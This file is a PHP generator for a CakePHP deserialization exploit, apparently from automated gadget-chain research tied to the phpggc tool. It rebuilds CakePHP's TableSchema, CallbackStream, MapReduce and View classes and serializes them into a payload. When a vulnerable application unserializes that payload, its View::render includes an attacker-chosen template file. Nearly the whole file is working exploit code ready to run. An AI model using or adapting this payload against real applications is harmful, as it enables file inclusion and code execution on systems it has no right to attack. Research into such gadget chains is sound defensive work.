<?php
/**
 * PHP deserialization-chain payload generator
 * project: cakephp  chain: fr-x3
 * chain: TableSchema::__unserialize → sprintf cast -> CallbackStream -> MapReduce -> [View,'render'] (_data template) → include -> php://stdout — View.php:1195
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-x3.php > payload.ser
 */

namespace Cake\Database\Schema {
#[\AllowDynamicProperties]
class TableSchema {
    public $_table;
    public $_columns;
    public $_typeMap;
    public $_indexes;
    public $_constraints;
    public $_options;
    public $_temporary;
}
}

namespace Cake\Http {
#[\AllowDynamicProperties]
class CallbackStream {
    public $callback;
}
}

namespace Cake\Collection\Iterator {
#[\AllowDynamicProperties]
class MapReduce {
    public $_intermediate;
    public $_result;
    public $_executed;
    public $_data;
    public $_mapper;
    public $_reducer;
    public $_counter;
}
}

namespace Cake\View {
#[\AllowDynamicProperties]
class View {
    public $_helpers;
    public $Blocks;
    public $plugin;
    public $name;
    public $helpers;
    public $templatePath;
    public $template;
    public $layout;
    public $layoutPath;
    public $autoLayout;
    public $viewVars;
    public $_ext;
    public $subDir;
    public $theme;
    public $elementCache;
    public $configMergeStrategy;
    public $_passedVars;
    public $_defaultConfig;
    public $_paths;
    public $_pathsForPlugin;
    public $_parents;
    public $_current;
    public $_currentType;
    public $_stack;
    public $_viewBlockClass;
    public $_eventClass;
    public $_config;
    public $_configInitialized;
}

#[\AllowDynamicProperties]
class ViewBlock {
    public $_blocks;
    public $_active;
    public $_discardActiveBufferOnEnd;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Cake\\Database\\Schema\\TableSchema'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_table", "\x00*\x00_columns", "\x00*\x00_typeMap", "\x00*\x00_indexes", "\x00*\x00_constraints", "\x00*\x00_options", "\x00*\x00_temporary"];
setp($v1, "_table", "hunt");
setp($v1, "_columns", []);
setp($v1, "_typeMap", []);
$v7 = (new \ReflectionClass('Cake\\Http\\CallbackStream'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00callback"];
$v9 = (new \ReflectionClass('Cake\\Collection\\Iterator\\MapReduce'))->newInstanceWithoutConstructor();
$v9->__props = ["\x00*\x00_intermediate", "\x00*\x00_result", "\x00*\x00_executed", "\x00*\x00_data", "\x00*\x00_mapper", "\x00*\x00_reducer", "\x00*\x00_counter"];
setp($v9, "_intermediate", []);
setp($v9, "_result", []);
setp($v9, "_executed", false);
setp($v9, "_data", ["x" => "data/phpggc-hunt/projects/cakephp/expand/proof/fr-x3-template"]);
$v16 = (new \ReflectionClass('Cake\\View\\View'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00_helpers", "\x00*\x00Blocks", "\x00*\x00plugin", "\x00*\x00name", "\x00*\x00helpers", "\x00*\x00templatePath", "\x00*\x00template", "\x00*\x00layout", "\x00*\x00layoutPath", "\x00*\x00autoLayout", "\x00*\x00viewVars", "\x00*\x00_ext", "\x00*\x00subDir", "\x00*\x00theme", "\x00*\x00elementCache", "\x00*\x00configMergeStrategy", "\x00*\x00_passedVars", "\x00*\x00_defaultConfig", "\x00*\x00_paths", "\x00*\x00_pathsForPlugin", "\x00*\x00_parents", "\x00*\x00_current", "\x00*\x00_currentType", "\x00*\x00_stack", "\x00*\x00_viewBlockClass", "\x00*\x00_eventClass", "\x00*\x00_config", "\x00*\x00_configInitialized"];
setp($v16, "_helpers", null);
$v18 = (new \ReflectionClass('Cake\\View\\ViewBlock'))->newInstanceWithoutConstructor();
$v18->__props = ["\x00*\x00_blocks", "\x00*\x00_active", "\x00*\x00_discardActiveBufferOnEnd"];
setp($v18, "_blocks", []);
setp($v18, "_active", []);
setp($v18, "_discardActiveBufferOnEnd", false);
setp($v16, "Blocks", $v18);
setp($v16, "plugin", null);
setp($v16, "name", "");
setp($v16, "helpers", []);
setp($v16, "templatePath", "/");
setp($v16, "template", "data/phpggc-hunt/projects/cakephp/expand/proof/fr-x3-template");
setp($v16, "layout", "default");
setp($v16, "layoutPath", "");
setp($v16, "autoLayout", false);
setp($v16, "viewVars", []);
setp($v16, "_ext", ".php");
setp($v16, "subDir", "");
setp($v16, "theme", null);
setp($v16, "elementCache", "default");
setp($v16, "configMergeStrategy", "deep");
setp($v16, "_passedVars", [0 => "viewVars", 1 => "autoLayout", 2 => "helpers", 3 => "template", 4 => "layout", 5 => "name", 6 => "theme", 7 => "layoutPath", 8 => "templatePath", 9 => "plugin", 10 => "configMergeStrategy"]);
setp($v16, "_defaultConfig", []);
setp($v16, "_paths", [0 => ""]);
setp($v16, "_pathsForPlugin", []);
setp($v16, "_parents", []);
setp($v16, "_current", "");
setp($v16, "_currentType", "");
setp($v16, "_stack", []);
setp($v16, "_viewBlockClass", "Cake\\View\\ViewBlock");
setp($v16, "_eventClass", "Cake\\Event\\Event");
setp($v16, "_config", []);
setp($v16, "_configInitialized", false);
setp($v9, "_mapper", [0 => $v16, 1 => "render"]);
setp($v9, "_reducer", null);
setp($v9, "_counter", 0);
setp($v7, "callback", [0 => $v9, 1 => "getIterator"]);
setp($v1, "_indexes", ["hunt_idx" => ["type" => $v7]]);
setp($v1, "_constraints", []);
setp($v1, "_options", []);
setp($v1, "_temporary", false);

echo hunt_ws($v1);
}
